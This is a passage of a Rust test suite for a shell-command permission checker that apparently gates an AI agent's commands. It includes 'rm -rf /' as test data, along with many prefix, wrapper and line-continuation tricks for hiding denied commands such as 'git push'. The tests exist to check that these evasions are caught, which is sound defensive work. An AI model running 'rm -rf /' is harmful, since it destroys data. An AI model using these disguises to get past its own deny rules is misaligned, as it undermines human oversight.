        // A real file target is still undecomposable, so it prompts.
        assert_eq!(
            check_command_with_rules(">out git status", &[], &[], &allow),
            PermissionVerdict::Ask
        );

        // `<&N` and `<&-` duplicate a descriptor, so like `>&N` they carry no
        // file target and need no prompt.
        for cmd in ["<&0 git status", "0<&1 git status", "0<&- git status"] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Allow,
                "a descriptor duplication is not a file target: {cmd}"
            );
        }
    }

    #[test]
    fn test_brace_group_does_not_hide_a_denied_command() {
        let deny = vec!["rm -rf /".to_string()];

        for cmd in [
            "git status && { rm -rf / ; }",
            "git status && ! rm -rf /",
            "{ rm -rf / ; }",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &[]),
                PermissionVerdict::Deny,
                "shell grammar in front of a command must not defeat a deny rule: {cmd}"
            );
        }
    }

    /// The class behind the cases above: a prefix built from redirects,
    /// grouping, negation and separators does not change which command runs,
    /// so none of them may hide it from a deny rule.
    #[test]
    fn test_no_prefix_construct_can_hide_a_denied_command() {
        // Generated rather than listed, so no spacing variant depends on
        // someone remembering to write it out.
        const REDIRECTS: &[&str] = &[
            "2>&1",
            "1>&2",
            ">&2",
            "2>&-",
            ">out",
            ">>out",
            "<in",
            "2>/dev/null",
            ">/dev/null",
            ">$HOME/x",
            "<&0",
            // An explicit fd number belongs to the redirect, on both arms.
            "0<&1",
            "0<&-",
            "3<&0",
            "1<in",
            "0</dev/null",
            "0>&1",
            "3>out",
        ];
        const SEPARATORS: &[&str] = &[
            " ", "&", "&&", ";", "|", "||", "& ", "&& ", "; ", "| ", "|| ",
        ];
        // Not segment boundaries, so the command stays glued to them.
        const GRAMMAR: &[&str] = &["{ ", "! ", "{ ! ", "! { ", "} "];

        let mut prefixes = vec![String::new()];
        for redirect in REDIRECTS {
            for separator in SEPARATORS {
                prefixes.push(format!("{redirect}{separator}"));
                for grammar in GRAMMAR {
                    prefixes.push(format!("{grammar}{redirect}{separator}"));
                    prefixes.push(format!("ls && {grammar}{redirect}{separator}"));
                }
            }
            // Two redirects glued with no separator between them.
            for second in REDIRECTS {
                prefixes.push(format!("{redirect}{second} "));
            }
        }
        // A line continuation is elided by bash, joining the words either side.
        for lead in ["", "ls && ", "ls; ", "ls | "] {
            prefixes.push(format!("{lead}\\\n"));
            prefixes.push(format!("{lead}\\\r\n"));
        }
        for grammar in GRAMMAR {
            prefixes.push((*grammar).to_string());
            prefixes.push(format!("ls && {grammar}"));
        }
        for lead in ["ls && ", "ls; ", "ls | ", "ls & "] {
            prefixes.push(lead.to_string());
        }

        let deny = vec!["rm -rf /".to_string()];
        for prefix in &prefixes {
            let cmd = format!("{prefix}rm -rf /");
            assert_eq!(
                check_command_with_rules(&cmd, &deny, &[], &[]),
                PermissionVerdict::Deny,
                "prefix {prefix:?} hid the denied command: {cmd:?} segmented to {:?}",
                split_compound_command(&cmd)
            );
        }
        assert!(
            prefixes.len() > 600,
            "matrix collapsed to {}",
            prefixes.len()
        );
    }

    #[test]
    fn test_grammar_residue_never_widens_allow() {
        let allow = vec!["git:*".to_string()];

        // One segment, so nothing else can hold Allow back: if the stripped
        // form ever reaches the allow loop, this flips to Allow.
        assert_eq!(
            check_command_with_rules("! git status", &[], &[], &allow),
            PermissionVerdict::Default,
            "negation must not inherit the allow rule of the command it negates"
        );
    }

    #[test]
    fn test_unsupported_shell_wrapper_candidate_never_auto_allowed() {
        let allow = vec!["*".to_string()];
        for command in ["bash -lc 'git status'", "bash -e -c 'git status'"] {
            assert_eq!(
                check_command_with_rules(command, &[], &[], &allow),
                PermissionVerdict::Ask,
                "unsupported command-string wrapper must ask: {command:?}"
            );
        }
    }

    #[test]
    fn test_shell_wrapper_inner_deny_defers_inside_outer_compound() {
        let deny = vec!["rm:*".to_string()];
        let allow = vec!["*".to_string()];
        assert_eq!(
            check_command_with_rules(
                "bash -c 'git status; rm -rf /tmp/example' && cargo test",
                &deny,
                &[],
                &allow
            ),
            PermissionVerdict::Defer
        );
    }

    #[test]
    fn test_prefixed_shell_wrapper_inner_deny_defers() {
        let deny = vec!["git push:*".to_string()];
        let allow = vec!["*".to_string()];
        for cmd in [
            "env bash -c 'git push'",
            "env FOO=1 bash -c 'git push'",
            "FOO=1 bash -c 'git push'",
            "timeout 5 bash -c 'git push'",
            "nice -n 5 bash -c 'git push'",
            "time bash -c 'git push'",
            "nohup sh -c 'git push'",
            "command bash -c 'git push'",
            "exec bash -c 'git push'",
            "uv run bash -c 'git push'",
            "env FOO=1 timeout 5 bash -c 'git push'",
            "env zsh -c 'git status; git push'",
            "ls && env bash -c 'git push'",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Defer,
                "{cmd:?}"
            );
        }
    }

    #[test]
    fn test_prefixed_shell_wrapper_keeps_the_outer_verdict() {
        let allow = vec![
            "env:*".to_string(),
            "timeout:*".to_string(),
            "git status:*".to_string(),
        ];
        for cmd in [
            "env bash -c 'git status'",
            "timeout 5 bash -c 'git status'",
            "env bash -lc 'git status'",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Allow,
                "{cmd:?}"
            );
        }
        assert_eq!(
            check_command_with_rules("bash -c 'git status'", &[], &[], &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_line_continuation_is_joined_before_the_wrapper_check() {
        let deny = vec!["git push:*".to_string()];
        let allow = vec!["*".to_string()];
        for cmd in [
            "bash -c 'git \\\npush'",
            "bash -c \\\n'git push'",
            "bash \\\n-c 'git push'",
            "env bash -c 'git \\\npush' && ls",
            "timeout 5 bash -c 'git status; git \\\npush'",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Defer,
                "{cmd:?}"
            );
        }
        assert_eq!(
            check_command_with_rules(
                "bash -c 'git status' && ls 'git\\\n status'",
                &deny,
                &[],
                &allow
            ),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_deny_rule_reads_past_a_line_continuation_the_rewrite_joins() {
        let deny = vec!["git push:*".to_string()];
        let allow = vec!["*".to_string()];
        for cmd in [
            "D=1 \\\na1=x git push origin main",
            "D=\"a b\" \\\nx=1 git push origin main",
            "git status; x\\\n=1 git push origin main",
            "x=1 git\\\npush origin main",
            "x=1 git push\\\r\norigin main",
        ] {
            assert!(
                registry::rewrite_command(cmd, &[], &[]).is_some(),
                "{cmd:?}"
            );
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Deny,
                "{cmd:?}"
            );
        }
        let cmd = "git status && b\\\nash -c 'git push origin main'";
        assert!(registry::rewrite_command(cmd, &[], &[]).is_some());
        assert_eq!(
            check_command_with_rules(cmd, &deny, &[], &allow),
            PermissionVerdict::Defer
        );
        assert_eq!(
            check_command_with_rules(
                "git commit -m x && D=1 \\\na1=x git push origin main",
                &deny,
                &["git commit:*".to_string()],
                &allow
            ),
            PermissionVerdict::Deny
        );
        for cmd in [
            "D=1 \\\na1=x git status",
            "x=1 git log \\\n--oneline",
            "echo 'git \\\npush'",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Allow,
                "{cmd:?}"
            );
        }
    }

    #[test]
    fn test_ask_rule_reads_past_a_line_continuation_the_rewrite_joins() {
        let ask = vec!["git push:*".to_string()];
        let allow = vec!["*".to_string()];
        for cmd in [
            "D=1 \\\na1=x git push origin main",
            "x=1 git push\\\r\norigin main",
        ] {
            for allow_rules in [&allow[..], &[]] {
                assert_eq!(
                    check_command_with_rules(cmd, &[], &ask, allow_rules),
                    PermissionVerdict::Defer,
                    "{cmd:?}"
                );
            }
        }
        assert_eq!(
            check_command_with_rules("git push \\\norigin main", &[], &ask, &allow),
            PermissionVerdict::Ask
        );
        assert_eq!(
            check_command_with_rules("D=1 \\\na1=x git status", &[], &ask, &allow),
            PermissionVerdict::Allow
        );
        // A shell wrapper only a joined reading shows is not auto-allowed,
        // with no ask rule either.
        assert_eq!(
            check_command_with_rules("git status; ba\\\nsh -c 'git log'", &[], &[], &allow),
            PermissionVerdict::Defer
        );
    }

    #[test]
    fn test_wrapper_reached_by_the_rewrite_is_gated_for_deny_rules() {
        let deny = vec!["git push:*".to_string()];
        let allow = vec!["*".to_string()];
        let ten = format!("{}bash -c 'git push'", "exec ".repeat(10));
        let eleven = format!("{}bash -c 'git push'", "exec ".repeat(11));
        for cmd in [
            "FOO=a>/dev/null bash -c 'git push'",
            "FOO=a&>/dev/null timeout 5 bash -c 'git push'",
            "bash -c \\\n'git push'",
            "bash \\\n-c 'git push'",
            "timeout 5 \\\nbash -c 'git push'",
            "true &&\\\nbash -c 'git push'",
            "ls && FOO=a>/dev/null bash -c 'git push'",
            ten.as_str(),
        ] {
            assert!(
                registry::rewrite_command(cmd, &[], &[]).is_some(),
                "{cmd:?}"
            );
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Defer,
                "{cmd:?}"
            );
        }
        assert!(registry::rewrite_command(&eleven, &[], &[]).is_none());
        assert_eq!(
            check_command_with_rules(&eleven, &deny, &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_inner_deny_sees_past_a_prefix_inside_the_script() {
        let deny = vec!["git push:*".to_string()];
        let allow = vec!["*".to_string()];
        for cmd in [
            "env bash -c 'exec git push'",
            "env bash -c 'command git push'",
            "env bash -c 'env git push'",
            "env bash -c 'timeout 5 git push'",
            "env bash -c 'FOO=1 git push'",
            "env bash -c 'git status; ! exec git push'",
            "bash -c 'exec git push'",
            "bash -c 'nohup FOO=1 git push'",
            "bash -c 'env HUSKY=0 nohup git push x'",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Defer,
                "{cmd:?}"
            );
        }
        for cmd in [
            "env bash -c 'echo git push'",
            "env bash -c 'git -C . push'",
            "env bash -c 'HUSKY=0 git status'",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Allow,
                "{cmd:?}"
            );
        }
    }

    #[test]
    fn test_untouched_prefixed_wrapper_keeps_the_outer_verdict() {
        let deny = vec!["git push:*".to_string(), "rm:*".to_string()];
        let allow = vec!["*".to_string()];
        for cmd in [
            "uv run env  sh -ec \"git status\"",
            "\tenv zsh -ec 'git status' && ls",
            "( nice fish -lc '{ git status; }' && ls",
            "time -p sh -lc \"command git push\" ; ls",
            "env zsh -c '{ git status; }' && ls",
            "uv run bash -c \"git status\" | grep -rn x src",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Allow,
                "{cmd:?}"
            );
        }
    }

    #[test]
    fn test_user_transparent_prefix_wrapper_inner_deny_defers() {
        let deny = vec!["git push:*".to_string()];
        let allow = vec!["*".to_string()];
        let prefixes = vec!["direnv exec .".to_string()];
        assert_eq!(
            check_command_with_rules_and_prefixes(
                "direnv exec . bash -c 'git push'",
                &deny,
                &[],
                &allow,
                &prefixes
            ),
            PermissionVerdict::Defer
        );
        assert_eq!(
            check_command_with_rules_and_prefixes(
                "direnv exec . bash -c 'git status'",
                &[],
                &[],
                &allow,
                &prefixes
            ),
            PermissionVerdict::Allow
        );
        assert_eq!(
            check_command_with_rules("direnv exec . bash -c 'git push'", &deny, &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_shell_wrapper_word_as_argument_is_not_a_wrapper() {
        let deny = vec!["git push:*".to_string()];
        let allow = vec!["*".to_string()];
        for cmd in [
            r#"git commit -m "bash -c 'git push'""#,
            r#"git commit -m "/bin/sh -c 'git push' fix""#,
            "grep -rn bash -c src",
            "rg -t sh -c TODO src",
            "git log --oneline sh -c",
            "ssh host bash -c 'git status'",
            "docker run img sh -c 'ls'",
            r#"find . -name '*.rs' -exec sh -c 'wc -l "$1"' _ {} \;"#,
            r"git status \# sh -c x",
            "echo bash -c 'git push'",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Allow,
                "{cmd:?}"
            );
        }
    }

    #[test]
    fn test_deny_rule_in_argument_text_keeps_the_chain_rewritable() {
        let deny = vec!["rm:*".to_string()];
        let cmd = "git status && grep sh -c 'rm' f";
        assert_eq!(
            check_command_with_rules(cmd, &deny, &[], &["*".to_string()]),
            PermissionVerdict::Allow
        );
        assert_eq!(
            check_command_with_rules(cmd, &deny, &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_wrapper_suffix_arguments_are_not_a_second_wrapper() {
        let deny = vec!["git push:*".to_string()];
        let allow = vec!["*".to_string()];
        assert_eq!(
            check_command_with_rules(
                "bash -c 'git status' -- sh -c 'git push'",
                &deny,
                &[],
                &allow
            ),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_commented_shell_wrapper_text_is_not_a_wrapper() {
        let deny = vec!["git push:*".to_string()];
        let allow = vec!["*".to_string()];
        assert_eq!(
            check_command_with_rules("git status # bash -c 'git push'", &deny, &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_unreadable_wrapper_does_not_hide_a_later_inner_deny() {
        let deny = vec!["git push:*".to_string()];
        let allow = vec!["*".to_string()];
        assert_eq!(
            check_command_with_rules(
                r#"bash -c "$SCRIPT"; bash -c 'git push'"#,
                &deny,
                &[],
                &allow
            ),
            PermissionVerdict::Defer
        );
        assert_eq!(
            check_command_with_rules(r#"bash -c "$SCRIPT""#, &deny, &[], &allow),
            PermissionVerdict::Ask
        );
    }
}
